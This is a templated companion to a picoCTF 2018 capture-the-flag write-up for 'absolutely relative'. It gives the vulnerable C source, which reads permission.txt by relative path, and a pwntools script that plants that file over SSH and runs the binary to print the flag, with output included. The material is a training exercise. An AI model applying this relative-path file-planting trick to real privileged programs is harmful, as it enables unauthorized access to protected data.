# absolutely relative

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-70EF6ACCCEC160ED`
> Repository: Dvd848/CTFs
> Original path: 2018_picoCTF/absolutely relative.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2018_picoCTF/absolutely%20relative.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** picoCTF
**Difficulty:** 

## Description

In a filesystem, everything is relative ¯\_(ツ)_/¯. Can you find a way to get a flag from this program?

## Concept

In a filesystem, everything is relative ¯\_(ツ)_/¯. Can you find a way to get a flag from this program?

## Objective

Reproduce the documented solution for absolutely relative and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Description:
- Solution:
- Solution: (command 2)

## Tools

python, pwntools, file

## Phases

### analysis: Description:

In a filesystem, everything is relative ¯\_(ツ)_/¯. Can you find a way to get a flag from this program?

```c
#include 
#include 

#define yes_len 3
const char *yes = "yes";

int main()
{
    char flag[99];
    char permission[10];
    int i;
    FILE * file;

    file = fopen("/problems/absolutely-relative_0_d4f0f1c47f503378c4bb81981a80a9b6/flag.txt" , "r");
    if (file) {
    	while (fscanf(file, "%s", flag)!=EOF)
    	fclose(file);
    }   
	
    file = fopen( "./permission.txt" , "r");
    if (file) {
    	for (i = 0; i < 5; i++){
            fscanf(file, "%s", permission);
        }
        permission[5] = '\0';
        fclose(file);
    }
    
    if (!strncmp(permission, yes, yes_len)) {
        printf("You have the write permissions.\n%s\n", flag);
    } else {
        printf("You do not have sufficient permissions to view the flag.\n");
    }
    
    return 0;
}
```

### exploitation: Solution:

If we try to run the program from the directory it's located in, we find out that we don't have permissions: Luckily, the program tries to open the permissions.txt file using a relative path. This allows us to create such a file in a directory we have permissions for and call the executable using an absolute path. Output: The flag: <REDACTED_FLAG>

```c
file = fopen( "./permission.txt" , "r");
```

**Expected:** user@pico-2018-shell-3:/problems/absolutely-relative_0_d4f0f1c47f503378c4bb81981a80a9b6$ ./absolutely-relative
You do not have sufficient permissions to view the flag.
...
root@kali:/media/sf_CTFs/pico/absolutely_relative# python exploit.py --ssh_user=$pico_ssh_user
[+] Connecting to 2018shell3.picoctf.com on port 22: Done
[*] user@2018shell3.picoctf.com:
    Distro    Ubuntu 16.04
    OS:       linux
    Arch:     amd64
    Version:  4.4.0
    ASLR:     Enabled
[+] Starting remote process '/problems/absolutely-relative_0_d4f0f1c47f503378c4bb81981a80a9b6/absolutely-relative' on 2018shell3.picoctf.com: pid 394901
[+] Receiving all data: Done (70B)
[*] Stopped remote process 'absolutely-relative' on 2018shell3.picoctf.com (pid 394901)
You have the write permissions.
<REDACTED_FLAG>

### exploitation: Solution: (command 2)

If we try to run the program from the directory it's located in, we find out that we don't have permissions: Luckily, the program tries to open the permissions.txt file using a relative path. This allows us to create such a file in a directory we have permissions for and call the executable using an absolute path. Output: The flag: <REDACTED_FLAG>

```python
from pwn import *
import argparse
import os

EXECUTABLE = "absolutely-relative"
REMOTE_PATH = "/problems/absolutely-relative_0_d4f0f1c47f503378c4bb81981a80a9b6/"
SSH_SERVER = "2018shell3.picoctf.com"
PERMISSION_FILE_NAME = "permission.txt"
PERMISSION_FILE_CONTENT = "yes"

parser = argparse.ArgumentParser()
parser.add_argument("-s", "--ssh_user", help="Connect via SSH with the given username", required = True)
args = parser.parse_args()

s = ssh(host = SSH_SERVER, user = args.ssh_user)
s.write(PERMISSION_FILE_NAME, PERMISSION_FILE_CONTENT)
p = s.process(argv = [REMOTE_PATH + EXECUTABLE], cwd = s.cwd)
print p.recvall()
```

**Expected:** user@pico-2018-shell-3:/problems/absolutely-relative_0_d4f0f1c47f503378c4bb81981a80a9b6$ ./absolutely-relative
You do not have sufficient permissions to view the flag.
...
root@kali:/media/sf_CTFs/pico/absolutely_relative# python exploit.py --ssh_user=$pico_ssh_user
[+] Connecting to 2018shell3.picoctf.com on port 22: Done
[*] user@2018shell3.picoctf.com:
    Distro    Ubuntu 16.04
    OS:       linux
    Arch:     amd64
    Version:  4.4.0
    ASLR:     Enabled
[+] Starting remote process '/problems/absolutely-relative_0_d4f0f1c47f503378c4bb81981a80a9b6/absolutely-relative' on 2018shell3.picoctf.com: pid 394901
[+] Receiving all data: Done (70B)
[*] Stopped remote process 'absolutely-relative' on 2018shell3.picoctf.com (pid 394901)
You have the write permissions.
<REDACTED_FLAG>

## Source

- Repository: `Dvd848/CTFs`
- Path: `2018_picoCTF/absolutely relative.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2018_picoCTF/absolutely%20relative.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
